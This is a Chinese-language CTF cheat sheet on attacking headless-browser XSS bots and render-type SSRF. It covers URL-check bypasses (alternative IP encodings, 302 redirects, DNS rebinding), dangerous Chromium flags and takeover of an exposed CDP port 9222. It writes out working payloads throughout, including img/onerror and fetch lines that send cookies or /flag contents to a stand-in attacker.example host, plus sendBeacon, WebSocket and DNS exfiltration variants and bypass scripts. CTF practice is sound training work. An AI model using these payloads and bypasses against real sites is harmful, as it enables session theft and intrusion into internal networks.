---
title: "CTF Web - 无头浏览器渲染型 SSRF/XSS"
categories: ["web"]
topics:
  - "XSS Bot 的访问流程与 Cookie 注入"
  - "URL 校验绕过（IP 表示法、重定向、DNS Rebinding）"
  - "无头 Chromium 默认参数与危险开关"
  - "从 XSS 到带外回传的可用信道"
  - "CDP 调试端口（9222）暴露面"
  - "时序、竞争与一次性 token"
signals:
  - "页面提示提交 URL，机器人在 30 秒内访问"
  - "User-Agent 含 HeadlessChrome/ 且 navigator.webdriver 为 true"
  - "目标服务 9222 端口 /json/version 返回 webSocketDebuggerUrl"
  - "提交 URL 后 3-5 秒收到自建服务的 DNS 或 HTTP 回连"
  - "URL 白名单拒绝 127.0.0.1 但放行 127.1 / 0x7f000001"
  - "flag 只存在于 bot 访问后的 Cookie 或 /flag 响应里"
  - "进程参数含 --no-sandbox 或 --disable-web-security"
  - "file:// 提示 invalid scheme，view-source: 未拦截"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Web - 无头浏览器渲染型 SSRF/XSS

> **适用版本**：Puppeteer 22–24、Playwright 1.40–1.5x、Chrome/Chromium 112–13x（`--headless=new` 与旧 `--headless` 并存期）
> **最后更新**：2026-12-13
> **覆盖**：bot 访问模型、URL 校验绕过、无头浏览器参数与沙箱、XSS 带外信道、CDP 暴露、时序竞争
> **参考**：Puppeteer 文档、Playwright 文档、Chrome DevTools Protocol 规范、PortSwigger SSRF/XSS 章节

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- 页面出现"提交链接，管理员将在 30 秒内查看"且提交后无即时回显 → 这是独立的 XSS/SSRF Bot 服务，漏洞点在被访问的那一侧，不在提交框本身。
- 提交任意 URL 后 3–5 秒内自建 listener 收到请求，UA 为 `Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 ... HeadlessChrome/120.0.0.0` → bot 是容器内 Chromium，出网正常。
- 页面 JS 里出现 `navigator.webdriver` 判定或 `if (window.chrome)` 分支 → bot 检测逻辑，说明出题人预置了无头判定，考虑用真实渲染路径绕过。
- 目标 9222 端口开放且 `GET /json/version` 返回 `{"Browser": "Chrome/...", "webSocketDebuggerUrl": "ws://..."}` → 调试端口未鉴权，可直接接管浏览器，不必走 XSS。
- URL 黑名单只拦字面量 `127.0.0.1` 与 `localhost`，但 `http://127.1/`、`http://0x7f000001/`、`http://2130706433/`、`http://[::1]/` 仍被放行 → 校验基于字符串匹配，存在 IP 表示法绕过。
- 提交 `file:///etc/passwd` 返回 "invalid scheme"，但 `view-source:file:///flag`、`jar:file:///`、`filesystem:` 未报错 → scheme 黑名单不全，值得逐条试。
- flag 在 bot 访问后才写入 Cookie（`document.cookie` 可读）或仅在 bot 的 UA 下由 `/flag` 返回 → 必须让脚本在目标源内执行，纯 SSRF 读不到。
- Cookie 带 `HttpOnly` 且提交后值变化 → 放弃 `document.cookie`，转 CSRF：用同源请求自动带 Cookie 打内部接口，再把响应外带。
- 进程参数里出现 `--no-sandbox`、`--disable-web-security`、`--disable-site-isolation-trials` → 同源策略被关，任意 iframe 可跨域读 DOM。
- 同一 URL 第二次提交读不到 flag → 一次性 token，第一次访问后服务端即清 Cookie，必须一次打通。
- 提交框有长度/字符限制但服务端未复检 → 先把 payload 缩短（外链 JS），再做二次注入。

- 提交 URL 后 listener 先收到 `OPTIONS` 预检而不是 `GET` → bot 用 `fetch` 提交而非页面导航，此时 XSS 不适用，要按"普通 HTTP 客户端"设计 payload。
- 页面 JS 里有 `setTimeout(() => location.reload(), ...)` 或 `window.open(url)` → bot 可能在一次访问里二次导航，payload 要能经受刷新后重新执行。
- 前端调用 `/report`、`/submit` 时把 `url` 直接透传给服务端 → 提交接口本身可能是 SSRF 点（服务端预检），先单独测它，往往比等 bot 更快拿到回连。

**看到 X → 下一步做什么**

- 收到回连后先判"渲染还是抓取"：回连 UA 是 Chromium 且带 `sec-ch-ua` 头 → 真浏览器；是 `python-requests` → 只是服务端 HTTP 客户端，XSS 无效，改打 SSRF。
- 能回连但不能执行 JS → 查响应 `Content-Type` 是否被强制成 `text/plain`、CSP 是否拦 inline，改走外链脚本或 JSONP。
- Cookie 是 `HttpOnly` → 转 CSRF 打 `/admin`、`/api/flag`，用 `<form>` 自动提交或 `fetch(..., {credentials:'include'})`。
- 白名单是域名后缀 → 立刻上 DNS Rebinding：域名首次解析到公网、TTL 归零后解析到 `127.0.0.1`。
- 发现 9222 → 直接 CDP `Page.navigate` 到 `file:///flag` 或 `Runtime.evaluate` 读 DOM，跳过所有 XSS 环节。
- 有 `--disable-web-security` → 用 `<iframe src="http://internal/">` 加 `contentDocument` 直读，不需要 CORS。
- bot 会访问任意 scheme 且能出网 → 用 `file://` 读本地 flag 再 `fetch` 外带（`file://` 页面的 fetch 受同源限制，常需 `--allow-file-access-from-files`）。
- 提交有频率限制 → 先本地用 Puppeteer 复现 bot 环境，离线调 payload，最后只提交一次。

- 预检与 bot 的 UA 不同 → 分别记录两套 UA 与源 IP，构造"只在浏览器里生效"的 payload（依赖 `document.cookie`、`DOMContentLoaded`），避免预检阶段就暴露特征。

**补测清单（按序执行，命中即止）**

1. 提交 `http://<自建>/probe?a=1`，记录回连的 UA、源 IP、`sec-ch-ua`、`accept` 头。
2. `nmap -p 9222,9229,3000,8080 TARGET`，对 9222 试 `GET /json/version`、`/json/list`。
3. 逐条提交 IP 变体：`127.1`、`0x7f000001`、`2130706433`、`[::1]`、`0177.0.0.1`、`127.0.0.1.nip.io`。
4. 提交一个 302 到 `http://127.0.0.1:PORT/` 的公网 URL，看 bot 是否跟随跳转。
5. 在目标域找反射点，提交 `<img src=x onerror=fetch('//self/?c='+document.cookie)>`，看是否执行。
6. 用 `file:///flag`、`view-source:file:///flag`、`gopher://127.0.0.1:6379/_` 各提交一次，记录报错文案。

## 核心知识点

### bot 的典型实现与 Cookie 注入

- 常见骨架：`puppeteer.launch()` → `page.setCookie({name:'flag', value:FLAG, domain:'victim', httpOnly:false})` → `page.goto(userUrl, {waitUntil:'networkidle0'})` → `page.close()`。
- Cookie 注入两种时机：`browser.setCookie` 先于导航（对所有请求生效），或 `page.goto` 后由服务端 Set-Cookie 落盘；前者是 CTF 主流。
- `httpOnly:false` 才能被 `document.cookie` 读到；`httpOnly:true` 时只能靠 CSRF 或 XS-Leak（如 `window.length`、缓存探测）。
- Playwright 写法：`const ctx = await browser.newContext(); await ctx.addCookies([{name,value,domain,path}])`，domain 必须以 `.` 或完整域匹配，否则 Cookie 不下发。
- 访问流程常带 `Promise.race`/`setTimeout` 硬超时（10–30 s），页面卡住会直接关闭，所以 payload 要在 `DOMContentLoaded` 后立刻执行。
- 部分 bot 会先登录再访问：`page.type('#user', ...)`、`page.click('#login')`，此时 Cookie 是会话态，攻击点变成"登录后 CSRF"。
- bot 容器内通常有 `/flag` 文件与 `FLAG` 环境变量；`--no-sandbox` 是常态（容器内 root 无法开 sandbox）。
- 有 bot 会对提交的 URL 做二次抓取（`fetch(url)` 预检），预检 UA 与浏览器 UA 不同，可用 UA 差做指纹区分。

```javascript
// 典型 bot 骨架（复刻用，便于本地调 payload）
const puppeteer = require('puppeteer');
(async () => {
  const browser = await puppeteer.launch({ args: ['--no-sandbox', '--disable-dev-shm-usage'] });
  const page = await browser.newPage();
  await page.setCookie({ name: 'flag', value: process.env.FLAG, domain: 'victim.local', httpOnly: false });
  await page.goto(process.argv[2], { waitUntil: 'networkidle0', timeout: 20000 }).catch(() => {});
  await new Promise((r) => setTimeout(r, 3000));
  await browser.close();
})();
```

- `page.setCookie` 的 `domain` 必须与目标域匹配（或为其父域且带前导点），否则 Cookie 静默不下发，最容易被误判成"bot 没登录"。
- Cookie 默认 `sameSite: 'Lax'`：顶级导航的 GET 会带上，跨站 `fetch`/iframe 不带；bot 的首跳方式决定 Cookie 是否随请求发出。
- 有的 bot 在 `goto` 前先 `page.goto('about:blank')` 清状态，别指望靠上一次访问留下的 `localStorage` 或 `sessionStorage`。
- 也有的 bot 用 `page.evaluate` 把 flag 直接写进 DOM 而不是 Cookie；判据是源码里出现 `evaluate` 与字符串拼接，payload 应改读 `document.body.innerText`。

### URL 校验绕过：从字符串到解析器

- 危险写法：`if (url.includes('127.0.0.1') || url.includes('localhost')) deny`；`new URL(u).hostname === '127.0.0.1'` 比字符串匹配强，但仍可被 DNS 绕过。
- 等价 IP 形式：`127.1`、`127.0.1`、`0x7f000001`、`2130706433`、`0177.0.0.1`、`[::1]`、`[0:0:0:0:0:0:0:1]`、`[::ffff:127.0.0.1]`。
- 特殊域名：`localhost.`（尾点）、`LOCALHOST`、`127.0.0.1.nip.io`、`127.0.0.1.sslip.io`、`localtest.me` 都解析到回环。
- Userinfo 混淆：`http://victim.com@127.0.0.1/` 在部分解析器里 host 是 `127.0.0.1`，在朴素正则里匹配到的是 `victim.com`。
- 重定向绕过：校验只看提交的 URL，bot 跟随 302；跳转目标完全不受原校验约束（最常见的一击）。
- DNS Rebinding：攻击者域 TTL=0，第一次解析返回公网 IP 通过校验，第二次解析返回 `127.0.0.1`，浏览器重解析即命中内网。
- 校验在"提交时"而不是"访问时"：提交时解析一次、访问时再解析一次，中间换记录即可。
- 端口白名单（只放 80/443）可用 `302` 到 `http://127.0.0.1:6379/` 绕过，因为跳转不再复检端口。

```bash
# 一批等价回环写法，逐条喂给提交框
for u in "http://127.1/" "http://0x7f000001/" "http://2130706433/" \
         "http://0177.0.0.1/" "http://[::1]/" "http://127.0.0.1.nip.io/" \
         "http://localtest.me/" "http://127.0.0.1./"; do
  curl -s -o /dev/null -w "%{http_code} $u\n" "$u"
done
```

- `new URL('http://127.0.0.1').hostname` 已归一化为 `127.0.0.1`，但 `url.parse` 与手写正则不会；两套解析器混用是最常见的绕过点。
- 校验正则只锚定开头（`^https?://`）不锚定结尾时，`http://evil.com@127.0.0.1/` 与 `http://127.0.0.1/..@evil.com` 的结论会打架。
- host 段的百分号编码：`http://%31%32%37.0.0.1/`、`http://127.0.0.1%2f@evil/` 在不同解析器里一会儿是回环、一会儿是外域。
- 端口校验只看 `URL.port` 时，`http://127.0.0.1:80@evil.com/` 的 `port` 为空而 host 是 `evil.com`，反向构造可利用。
- 校验函数对 `data:`、`blob:`、`javascript:` 返回 `protocol` 而不是抛错，若只判 `startsWith('http')` 就漏掉了。

### 无头浏览器默认参数与危险开关

- 默认 `headless: true` → Chrome 112 起等价 `--headless=new`，与旧 headless 在 UA 与渲染上有差异（旧 UA 含 `HeadlessChrome`）。
- 容器内非 root 可用 sandbox；以 root 运行必须 `--no-sandbox`，否则 `Running as root without --no-sandbox is not supported`。
- `--disable-web-security`（常配 `--user-data-dir=/tmp/x`）：关闭同源策略，iframe 可跨域读 DOM，是"渲染型 SSRF"最肥的配置错误。
- `--allow-file-access-from-files`：`file://` 页面可 `fetch` 其他 `file://`，配合导航即可读 `/flag` 再外带。
- `--disable-features=IsolateOrigins,site-per-process`：关站点隔离，Spectre 类跨源读与 `iframe` 直读更容易。
- `--remote-debugging-port=9222`：暴露 CDP，未鉴权时直接控制浏览器；`--remote-debugging-address=0.0.0.0` 才对外可达。
- `--proxy-server=http://proxy:8080`：流量走代理，SSRF 时目标看到的是代理解析，绕过 IP 黑名单的另一种形态。
- Playwright 的 `browser.newContext({ ignoreHTTPSErrors: true })` 会容忍自签证书，配合内网 HTTPS 服务。
- `page.setDefaultNavigationTimeout(30000)` 与 `waitUntil: 'networkidle0'`：后者要求 500 ms 内无连接，长轮询页面会卡到超时。

### 从 XSS 到带外回传的信道

- 首选 `fetch('//attacker/?c='+encodeURIComponent(document.cookie), {mode:'no-cors'})`：no-cors 不读响应，但请求一定发出，不受 CORS 阻断。
- 图片信标 `<img src=x onerror="this.src='//attacker/?'+document.cookie">` 适合 CSP 允许 `img-src *` 的场景。
- `navigator.sendBeacon('//attacker/', document.cookie)`：POST，受 `connect-src` 约束。
- `new WebSocket('ws://attacker/')`：不受 CORS 限制，但受 `connect-src` 约束，适合长连接回传。
- DNS 外带：`new Image().src='//'+btoa(cookie)+'.attacker'`，仅在无法直连时用，长度受 63 字符标签限制。
- CSP 严苛时的替代：`<base href="//attacker/">` 劫持相对路径脚本；`<meta http-equiv="refresh" content="0;url=//attacker/?c=...">` 若 CSP 未禁 `navigate-to`。
- `Content-Security-Policy: script-src 'self'` 下，优先找目标站的 JSONP 端点、上传的 JS、`/static/` 可控文件。
- 同源读 flag 而不外带：`fetch('/flag').then(r=>r.text()).then(t=>fetch('//attacker/?'+btoa(t)))`，两次请求都在页面上下文，Cookie 自动带。

```html
<!-- 最小带外 payload，放在被 bot 访问的反射点里 -->
<img src=x onerror="fetch('//attacker.example/?c='+encodeURIComponent(document.cookie),{mode:'no-cors'})">
```

### CDP 调试端口（9222）暴露面

- 发现：`GET http://host:9222/json/version` 返回 `Browser`、`Protocol-Version`、`webSocketDebuggerUrl`。
- `GET /json/list` 列出所有 target（含 `type: page`、`url`、`webSocketDebuggerUrl`），拿到页面级 ws 地址。
- 接管方式：连上 `webSocketDebuggerUrl` 后发 `Page.navigate` 到 `file:///flag`，再 `Runtime.evaluate` 取 `document.body.innerText`。
- 无外部依赖时可用 `websocat` 手工发帧，或用 Python 的 `websocket-client` 写 20 行脚本。
- CDP 的 `Target.createTarget` 可开新页面，`Page.captureScreenshot` 可截图（含 flag 页面），`Network.getResponseBody` 可抓响应体。
- 只读 vs 可写：老版本 Chrome 的 `/json/new` 需 `PUT`，新版本默认禁用；`/json/close` 与 `/json/activate` 变化类似。
- 端口暴露常见于"出题人为了远程调试"或 Docker `-p 9222:9222`，扫端口时应并入常规字典。
- 与 SSRF 组合：不能直连 9222 时，用目标站 SSRF 打 `http://127.0.0.1:9222/json/list` 拿到 ws 地址（WS 需要升级协议，普通 SSRF 只能拿 HTTP 部分）。

### 时序、竞争与一次性 token

- bot 的 flag Cookie 常在下一次访问前被覆盖/清空，提交两次通常只有第一次有效。
- `page.goto` 默认等 `load`，若 payload 依赖 `DOMContentLoaded` 后插入的 DOM，要用 `setTimeout(0)` 或 `requestIdleCallback` 抢在关闭前。
- 服务端"访问后清 Cookie"与"bot 读页面"之间存在窗口，payload 应在首个 tick 就发出带外请求，不要等资源加载。
- 竞争打内部接口：CSRF 提交 + 大量并发，利用服务端非幂等接口（兑换、限额）在 bot 会话上重复执行。
- 硬超时 10 s 的 bot，无法用长轮询等二次注入结果；先在本地 Puppeteer 里测 payload 的端到端延迟。
- 多次提交的观察手段：每次 payload 带唯一 nonce（`?n=<random>`），从回连日志里判断是哪次触发、是否被缓存。
- `waitUntil:'networkidle0'` 下，页面里挂一个永不结束的 `fetch` 会让 bot 一直等到超时，可用于延长窗口（也可用于 DoS）。
- Chrome 的 bfcache 与 service worker 会让第二次访问走缓存，注意 `no-store` 与注册 SW 造成的脏状态。

## 攻击链与解题流程

### Step 1

**目的**：确认 bot 真实存在、是浏览器还是 HTTP 客户端、能否出网，并测出访问延迟。

**命令**：`python3 -m http.server 8000` 起 listener，提交 `http://<公网IP>:8000/probe`，观察 `nc -lvnp 8000` 的请求行与 UA。

**失败分支**：无回连时改提交 `http://<域名>/?x=1` 并看 DNS 日志（自建权威 DNS 或用 `interactsh`）；若 bot 不出网，转纯 SSRF 打内网，把 flag 写到目标可从外部读的位置。

### Step 2

**目的**：摸清 URL 校验规则，找到一条能到达内网/回环的入口。

**命令**：批量提交 `127.1`、`0x7f000001`、`2130706433`、`[::1]`、`127.0.0.1.nip.io`，每个都指向同一个 listener 的 8000 端口，比对哪些被拒。

**失败分支**：全部被拒时，改测 302 重定向（公网 URL 跳内网）、`@` userinfo、`%2f` 编码路径；仍不行则走 DNS Rebinding，把 TTL 设为 0 并在两次解析间切换记录。

### Step 3

**目的**：在目标源内拿到执行点（反射/存储 XSS），或拿到能读内部资源的 SSRF 原语。

**命令**：`curl -s 'https://target/search?q=<script>location="//attacker/?"+document.cookie</script>'` 先确认反射未转义；提交给 bot 时用 `<img src=x onerror=...>` 规避 CSP 的 `script-src`。

**失败分支**：内联被 CSP 拦时找 JSONP/上传 JS；反射点被 `htmlspecialchars` 时转存储型（评论、昵称、文件名）；完全无 XSS 时改做 SSRF → 读内网管理面。

### Step 4

**目的**：把读到的 flag 或内部数据外带，绕过 Cookie 的 HttpOnly 与 CSP 的 `connect-src`。

**命令**：`<img src=x onerror="fetch('/flag').then(r=>r.text()).then(t=>location='//attacker/?'+btoa(t))">`，listener 记 `GET /?<base64>`。

**失败分支**：`connect-src 'none'` 时改 `location.href` 顶层跳转（受 `navigate-to` 约束）；仍不行则用 DNS 前缀外带，或把 flag 写进目标站可读的存储（评论内容）后再自己取。

### Step 5

**目的**：稳定复现并处理一次性 token，固化 exp。

**命令**：把 payload 包成脚本，一次提交后解析 listener 日志：`python3 exploit.py --target https://t --collab http://me:8000`，日志里 grep `flag{`。

**失败分支**：第二次提交失效时，改为一次提交携带多路回传（fetch + img + ws 并发）；若 bot 只在特定路径注入 Cookie，改为让 payload 先 `location='https://victim/'` 再执行，确保 Cookie 域匹配。

## 常见变体与绕过

- **IP 字面量绕过**：校验用字符串匹配；判据是 `http://127.1/` 通过而 `http://127.0.0.1/` 被拒。
- **302 跳转绕过**：只校验首跳 URL；判据是提交公网 URL 后 listener 收到来自目标内网网段的请求，或内网端口响应时间显著变化。
- **DNS Rebinding**：域名两次解析不同；判据是同一 URL 首次通过校验、随后命中 `127.0.0.1`，且响应体出现内网服务特征（如 `redis_version`）。
- **Userinfo 混淆**：`http://victim.com@127.0.0.1/`；判据是正则判 `victim.com` 为安全域、但浏览器实际连回环。
- **IPv6 与映射地址**：`[::ffff:127.0.0.1]`；判据是 IPv4 黑名单全生效而该写法仍回连成功。
- **scheme 黑名单不全**：只禁 `file:`；判据是 `view-source:`、`jar:`、`filesystem:`、`gopher:` 报错文案不同（无效 URL vs 拒绝访问）。
- **HttpOnly 转 CSRF**：Cookie 读不到但请求自动带；判据是目标 `/api/me` 在 bot 会话下返回 200 而匿名 401。
- **CSP 外链绕过**：`script-src 'self'`；判据是站内可直接访问的 `.js` 上传/JSONP 端点返回 200 且可执行。
- **`--disable-web-security`**：同源策略关闭；判据是跨域 `iframe.contentDocument.body.innerText` 能读到的内容与直连一致。
- **CDP 直连**：9222 未鉴权；判据是 `/json/list` 无需任何头即返回 target 数组。
- **`file://` 直读**：bot 允许 `file:` 且未加 `--allow-file-access-from-files` 时，只能导航不能 fetch；判据是 `file:///flag` 直接显示到截图或 DOM 里。

- **预检与导航分离**：服务端先 `fetch` 校验，再交给浏览器；判据是同一 URL 在 listener 上出现两次请求，UA 与源 IP 不同。
- **`page.evaluate` 注入**：flag 写进 DOM 而不落 Cookie；判据是 bot 源码出现 `evaluate`，payload 要改读 `document.body.innerText`。
- **每次新建 context**：`browser.newContext()` 隔离状态；判据是第二次提交读不到上一次的 `localStorage`，必须一次 payload 完成全部动作。

## 工具与脚本模板

- `python3 -m http.server` / `nc -lvnp 8000`：最小 listener，看请求行、UA、源 IP。
- `interactsh-client`：带外 DNS/HTTP 回连，适合 bot 只出 DNS 或需要记录时间戳的场景。
- `puppeteer`（Node）：本地复刻 bot，`page.setCookie` + `page.goto` 一小时内可迭代几十版 payload。
- `playwright`（Python/Node）：多浏览器内核，`context.addCookies` 更贴近出题人写法。
- `chromium --headless=new --no-sandbox --dump-dom URL`：一行渲染并打印 DOM，验证 XSS 是否执行（`--virtual-time-budget=5000` 控制等待）。
- `websocat ws://host:9222/devtools/page/<id>`：手工发 CDP 帧，验证 9222 接管。
- `nmap -p 9222,9229,3000,8080 -sV`：bot 服务端口发现，9222 是 CDP，9229 是 Node inspector。
- `curl -s http://host:9222/json/version` / `/json/list`：确认调试端口与 target 列表。
- `dig +short A 域名`（改 TTL 观察）：验证 DNS Rebinding 生效。
- `ffuf`/`gobuster`：枚举站内可控上传点与 JSONP 端点，为 CSP 绕过找 `'self'` 资源。
- `node -e "..."`：快速起一个 302 跳转服务，测试重定向绕过。
- `tcpdump -i any port 8000 -A`：确认回连内容与时间，排查"看起来通了其实没通"。

```python
# 提交 URL 并抓回连（依赖：requests；listener 用 http.server 另起）
import base64, http.server, socketserver, threading, requests

class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        print("HIT", self.path, self.headers.get("User-Agent"))
        self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
    def log_message(self, *a): pass

threading.Thread(target=socketserver.TCPServer(("", 8000), H).serve_forever, daemon=True).start()
requests.post("https://target/submit", data={"url": "http://YOUR_IP:8000/p?n=1"}, timeout=10)
```

- `chrome --headless=new --no-sandbox --virtual-time-budget=5000 --dump-dom URL`：单命令拿到渲染后的 DOM，确认 payload 是否被执行。
- `node -e "require('http').createServer(...)"`：30 秒起一个固定 302 的跳板服务，专测重定向绕过。

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| listener 收到请求但页面脚本没执行 | bot 只是 `fetch` 抓取，不是浏览器渲染 | 看 UA 与 `sec-ch-ua`；无 `sec-ch-ua` 转纯 SSRF |
| XSS 不触发，响应是转义后的文本 | 反射点做了 HTML 实体编码 | 换注入上下文（属性、`<script>` 内、JS 字符串），或用存储型 |
| `document.cookie` 为空 | Cookie 是 `HttpOnly` 或 domain 不匹配（父域 vs 子域） | 改 CSRF 或先 `location` 到 Cookie 所在域 |
| `fetch('//attacker')` 被拦 | CSP `connect-src` 不含外域 | 改 `img-src` 信标或顶层 `location` 跳转 |
| 提交两次只有第一次有效 | flag Cookie 一次性，访问后清空 | 一次 payload 多路并发回传，不在第二次提交上赌 |
| 被打回"URL 不合法"但 curl 能访问 | 校验用 `new URL()` 且要求端口 80/443 | 走 302 跳转到目标端口，或用 `http://host:80` 借跳板 |
| 本地能打通、打 bot 不通 | 本地 Chrome 未开 `--no-sandbox`/网络策略不同 | 用同版本容器复刻 `--no-sandbox` 与代理设置 |

- 验证：回连必须带 `sec-ch-ua` 或 `User-Agent: HeadlessChrome` 且时间戳与提交时间差 < 60 s，才能确认"这是 bot 的请求"。
- 验证：判定 XSS 执行要看到 payload 内的唯一 nonce 出现在回连 URL 中，而不是只看"收到了请求"。
- 验证：DNS Rebinding 要抓到两次解析记录（首次公网、二次回环）与内网响应体特征，仅凭超时不算。
- 验证：CDP 接管要能执行 `Runtime.evaluate` 并拿到返回值，`/json/list` 200 只说明端口活着。
- 验证：CSRF 路线要看到 bot 会话下 `/api/me`（或等价鉴权接口）返回的身份字段与匿名不同。

## 进阶方向

- 搭建三套 bot（Puppeteer 默认、`--no-sandbox`、`--disable-web-security`），量化同一 payload 在三种配置下的可读范围差异。
- 用 `--headless=new` 与旧 `headless` 各跑一遍，对比 UA、`navigator.webdriver`、`chrome.runtime` 可见性，建立指纹表。
- 实测 Chrome 对 `127.1`、`0177.0.0.1`、`[::ffff:127.0.0.1]` 的解析行为，形成"浏览器 vs Node vs Python"三套解析器差异矩阵。
- 复现 DNS Rebinding 的完整时序：TTL=0 的权威 DNS + 两次 A 记录切换，记录浏览器何时重新解析（导航 vs 子资源）。
- 研究 CSP 与 Trusted Types 同时开启时 `<script src>` 之外的可执行面（JSONP、`importScripts`、`<base>` 劫持）。
- 测 CDP 在只读模式下的信息泄露（`Network.getResponseBody`、`Page.captureScreenshot`）到写入（`Page.navigate`）的边界。
- 构造一次性 token 的竞争实验：并发多路 payload + service worker 缓存，量化"首请求窗口"长度。

- 对比 `page.setCookie` 与 `context.addCookies` 在 `domain`/`url` 参数上的语义差异，把"Cookie 没下发"的排查路径固化成检查表。
- 用 Chrome 的启动开关组合复刻 bot 环境（`--no-sandbox`、`--disable-web-security`、`--allow-file-access-from-files`），建立"配置 → 可读范围"的对照表。

## 参考来源

- Puppeteer 官方文档与 API：https://pptr.dev/ （访问于 2026-12-13）
- Playwright Browser/Context API：https://playwright.dev/docs/api/class-browser （访问于 2026-12-13）
- Chrome DevTools Protocol（Page/Runtime 域）：https://chromedevtools.github.io/devtools-protocol/ （访问于 2026-12-13）
- Chrome 无头模式说明（`--headless=new`）：https://developer.chrome.com/docs/chromium/new-headless （访问于 2026-12-13）
- PortSwigger SSRF 专题：https://portswigger.net/web-security/ssrf （访问于 2026-12-13）
- PortSwigger XSS 专题：https://portswigger.net/web-security/cross-site-scripting （访问于 2026-12-13）
- HTML 标准（浏览上下文与源）：https://html.spec.whatwg.org/multipage/browsers.html （访问于 2026-12-13）
